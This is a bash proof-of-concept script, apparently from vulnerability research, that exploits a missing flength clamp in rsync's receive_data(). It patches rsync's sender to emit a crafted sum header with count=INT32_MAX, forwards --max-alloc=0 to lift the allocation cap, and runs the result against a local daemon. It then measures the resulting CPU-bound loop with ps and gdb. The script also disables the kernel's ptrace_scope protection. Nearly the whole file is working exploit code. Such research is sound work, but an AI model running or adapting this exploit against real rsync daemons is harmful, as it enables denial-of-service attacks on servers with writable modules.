#!/bin/bash
# ---------------------------------------------------------------------------
# R-01 protocol-level PoC: rsync 3.5.2 receive_data() missing flength clamp
#
# Threat model: a peer acting as rsync *sender* (client pushing to a writable
# daemon module) negotiates --append-verify (client forwards two --append args,
# server increments append_mode to 2) and then emits a crafted sum header with
# count=INT32_MAX, blength=MAX_BLOCK_SIZE.
#
# The receiver computes sum.flength = count * blength without clamping it to
# the on-disk basis size, then loops `for (j=CHUNK_SIZE; j<flength; ...)`.
# The sender-side counterpart match.c:441-449 DOES clamp s->flength to len.
#
# Method: patch ONLY the sender's write_sum_head() call to emit the crafted
# header (simulates a hostile peer). The receiver binary is UNMODIFIED.
# Evidence = elapsed time, child CPU, gdb backtrace + sum.flength value.
# ---------------------------------------------------------------------------
set -u
R=/root/vulnresearch
W=$R/work
P=$R/poc/rsync_r01
L=/root/vulnresearch/logs
GOOD=$W/rsync-asan/rsync
EVIL=$W/rsync-evil/rsync
PORT=8873
elapsed(){ awk -v a="$1" -v b="$2" 'BEGIN{printf "%.2f", b-a}'; }

echo "=== [0] prerequisites ==="
[ -x "$GOOD" ] || { echo "MISSING good rsync: $GOOD"; exit 1; }
mkdir -p "$P/src" "$P/dest" "$P/logs"

echo "=== [1] build malicious sender (sender.c only) ==="
rm -rf "$W/rsync-evil"
cp -a "$W/rsync-asan" "$W/rsync-evil"
python3 - <<'PY'
p = "/root/vulnresearch/work/rsync-evil/sender.c"
s = open(p).read()
old = "\t\twrite_ndx_and_attrs(f_out, ndx, iflags, fname, file, fnamecmp_type, xname, xlen);\n\t\twrite_sum_head(f_xfer, s);"
new = """\t\twrite_ndx_and_attrs(f_out, ndx, iflags, fname, file, fnamecmp_type, xname, xlen);
\t\t{
\t\t\t/* PoC ONLY: simulate a hostile peer emitting a crafted sum header. */
\t\t\tstruct sum_struct evil = *s;
\t\t\tconst char *wb = getenv("WB_EVIL_COUNT");
\t\t\tif (wb) {
\t\t\t\tevil.count = (int32)strtol(wb, NULL, 10);
\t\t\t\tevil.blength = 131072; /* MAX_BLOCK_SIZE for protocol >= 30 */
\t\t\t\tevil.remainder = 0;
\t\t\t\tfprintf(stderr, "WB_INJECT count=%d blength=%d s2length=%d\\n",
\t\t\t\t\t(int)evil.count, (int)evil.blength, evil.s2length);
\t\t\t}
\t\t\twrite_sum_head(f_xfer, &evil);
\t\t}"""
if old not in s:
    i = s.find("write_sum_head(f_xfer")
    raise SystemExit("PATCH_ANCHOR_NOT_FOUND near: " + repr(s[max(0,i-140):i+40]))
open(p, "w").write(s.replace(old, new, 1))
open("/root/vulnresearch/work/rsync-evil/.wb_patched", "w").write("ok")
print("PATCHED sender.c")
PY
[ -f "$W/rsync-evil/.wb_patched" ] || { echo "PATCH_FAIL (anchor mismatch)"; exit 1; }
( cd "$W/rsync-evil" && make -j6 > "$L/rsync_evil_make.log" 2>&1 ) || {
    echo "EVIL_BUILD_FAIL"; tail -30 "$L/rsync_evil_make.log"; exit 1; }
grep -q "WB_INJECT" "$W/rsync-evil/sender.c" || { echo "PATCH_NOT_APPLIED"; exit 1; }
echo "EVIL_BUILD_OK (patch verified)"

echo "=== [2] fixtures ==="
# 1 MiB source; receiver holds a 512 KiB *prefix*. --append only grows files,
# so a shorter non-empty target is required to enter receive_data()/delta path.
dd if=/dev/urandom of="$P/src/basis.bin" bs=1K count=1024 status=none
reset_basis(){ head -c 524288 "$P/src/basis.bin" > "$P/dest/basis.bin"; }
reset_basis
cat > "$P/rsyncd.conf" <<EOF
pid file = $P/rsyncd.pid
port = $PORT
address = 127.0.0.1
use chroot = no
max connections = 4
log file = $P/logs/rsyncd.log
transfer logging = no
[test]
  path = $P/dest
  read only = no
  uid = root
  gid = root
EOF

echo "=== [3] start UNMODIFIED receiver daemon ==="
export ASAN_OPTIONS=detect_leaks=0:abort_on_error=0:halt_on_error=0
export UBSAN_OPTIONS=halt_on_error=0
echo 0 > /proc/sys/kernel/yama/ptrace_scope 2>/dev/null
"$GOOD" --daemon --config="$P/rsyncd.conf" --no-detach > "$P/logs/daemon.log" 2>&1 &
DPID=$!
sleep 2
if ! kill -0 "$DPID" 2>/dev/null; then echo "DAEMON_FAIL"; cat "$P/logs/daemon.log"; exit 1; fi
echo "DAEMON_PID=$DPID BASIS_SIZE=$(stat -c%s "$P/dest/basis.bin")"

echo "=== [4] CONTROL: normal --append-verify ==="
reset_basis
S=$(date +%s.%N)
timeout 25 "$GOOD" -a --no-W --append-verify --port=$PORT \
    "$P/src/basis.bin" rsync://127.0.0.1/test/ > "$P/logs/control.log" 2>&1
CRC=$?
E=$(date +%s.%N)
echo "CONTROL_RC=$CRC ELAPSED=$(elapsed "$S" "$E")s DEST_SIZE=$(stat -c%s "$P/dest/basis.bin" 2>/dev/null)"

echo "=== [5] EXPERIMENT: crafted sum header + forwarded --max-alloc=0 ==="
# --max-alloc=0 is forwarded by server_options() (options.c:3104); the daemon
# then raises its per-allocation cap, removing the --max-alloc backstop that
# stopped the plain crafted-header case at fileio.c:366.
reset_basis
S=$(date +%s.%N)
timeout 15 env WB_EVIL_COUNT=2147483647 "$EVIL" -a --no-W --append-verify --max-alloc=0 --port=$PORT \
    "$P/src/basis.bin" rsync://127.0.0.1/test/ > "$P/logs/evil.log" 2>&1 &
EPID=$!
sleep 5
echo "--- all rsync processes ---"
ps -eo pid,ppid,pcpu,rss,time,args --sort=-pcpu | grep -E "[r]sync" | head -12
CHILD=$(ps -eo pid,pcpu,args --sort=-pcpu | awk '/[r]sync/ {print $1; exit}')
echo "RECEIVER_CHILD_PID=$CHILD"
if [ -n "$CHILD" ] && [ "$CHILD" != "$DPID" ]; then
    echo "--- process state (CPU / RSS / accumulated time) ---"
    ps -o pid,pcpu,rss,time,stat,cmd -p "$CHILD" 2>/dev/null
    echo "--- gdb backtrace + loop locals ---"
    gdb -q -p "$CHILD" -batch \
        -ex "set pagination off" \
        -ex "bt 12" \
        -ex "frame 0" -ex "p sum.flength" -ex "p j" -ex "p offset" \
        -ex "frame 1" -ex "p sum.flength" -ex "p j" -ex "p offset" \
        -ex "frame 2" -ex "p sum.flength" -ex "p j" -ex "p offset" \
        -ex "frame 3" -ex "p sum.flength" -ex "p j" -ex "p offset" \
        2>&1 | grep -vE "^\[|^Reading|^Attaching|^\(No debugging" | head -70
fi
wait "$EPID" 2>/dev/null
ERC=$?
E=$(date +%s.%N)
echo "EXPERIMENT_RC=$ERC ELAPSED=$(elapsed "$S" "$E")s DEST_SIZE=$(stat -c%s "$P/dest/basis.bin" 2>/dev/null)"

echo "=== [6] ASan / error check ==="
grep -hE "ERROR: AddressSanitizer|runtime error:|Invalid checksum|error in" \
    "$P/logs/control.log" "$P/logs/evil.log" "$P/logs/daemon.log" 2>/dev/null | head -20 || echo "none"
echo "--- control ---"; tail -6 "$P/logs/control.log"
echo "--- experiment ---"; tail -10 "$P/logs/evil.log"
echo "--- injection marker ---"
grep -h "WB_INJECT" "$P/logs/evil.log" "$P/logs/daemon.log" 2>/dev/null | head -5 || echo "NO_INJECTION_MARKER"

echo "=== [7] cleanup ==="
for p in $(ps -eo pid,args | awk '/[r]sync-(asan|evil)\/rsync/ {print $1}'); do kill -9 "$p" 2>/dev/null; done
sleep 1
echo "remaining=$(ps -eo args | grep -cE '[r]sync-(asan|evil)/rsync' 2>/dev/null)"
echo "core_pattern=$(cat /proc/sys/kernel/core_pattern)"
echo "DONE"
